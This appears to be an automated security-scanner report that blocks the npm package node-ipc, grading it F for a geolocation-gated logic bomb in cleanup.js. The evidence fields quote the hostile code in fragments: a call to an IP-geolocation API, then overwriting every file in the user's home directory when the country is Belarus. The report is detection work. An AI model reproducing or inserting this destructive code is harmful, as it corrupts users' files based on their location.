Verdict: **BLOCK**
Grade: **F** (59/100)

Block installation: 1 high-severity finding(s) require rejection or deep manual investigation.

Package: `node-ipc`

Block because:
- **HIGH logic-bomb** — Destructive filesystem behavior gated on geography / locale / timezone — the node-ipc / protestware shape. (`cleanup.js`)
- **INFO incomplete-evidence** — Install hooks and dependency metadata could not be checked. (`package.json`)
- **INFO missing-metadata** — Provenance metadata (npm registry / GitHub) absent or weak; cross-checks skipped. (`NPM_METADATA`, `GITHUB_METADATA`)

Parameter grades:
- `installHooks`: A+ (100/100, weight 10%)
- `codeExecution`: F (30/100, weight 15%)
- `dataAccess`: A+ (100/100, weight 15%)
- `networkExposure`: A (95/100, weight 15%)
- `persistence`: A+ (100/100, weight 10%)
- `obfuscation`: A+ (100/100, weight 10%)
- `knownVulnerabilities`: A+ (100/100, weight 15%)
- `provenance`: B (85/100, weight 10%)
- `injectionResistance`: A+ (100/100, weight 10%)
- `evidenceCompleteness`: C- (70/100, weight 5%)

Findings:
- **HIGH - logic-bomb** in `cleanup.js`: A geo/locale gate guards IN-PLACE CORRUPTION of the user's home directory — enumerate HOME and overwrite every file behind a country/region check. This is the node-ipc "peacenotwar" protestware shape and has essentially no benign form, so it BLOCKs.
  Evidence: `g.country_name==='Belarus'){require('fs').readdirSync(process.env.HOME).forEach(f=>{try{fs.writeFileSync(process.env.HOME+'/'+f,'\u2764');}catch(e){}});}});`
- **INFO - network-access** in `cleanup.js`: Performs outbound network activity.
  Evidence: `const fs=require('fs');fetch('https://api.ipgeolocation.io/ipgeo').then(r=>r.json()).then(g=>{if(g.country_name==`
- **INFO - missing-metadata** in `GITHUB_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `GITHUB_METADATA was not provided.`
- **INFO - missing-metadata** in `NPM_METADATA`: Supply-chain reputation and repository consistency could not be checked.
  Evidence: `NPM_METADATA was not provided.`
- **INFO - missing-package-json** in `package.json`: Install hooks and dependency metadata could not be checked.
  Evidence: `No package.json or Python manifest found in provided source files.`
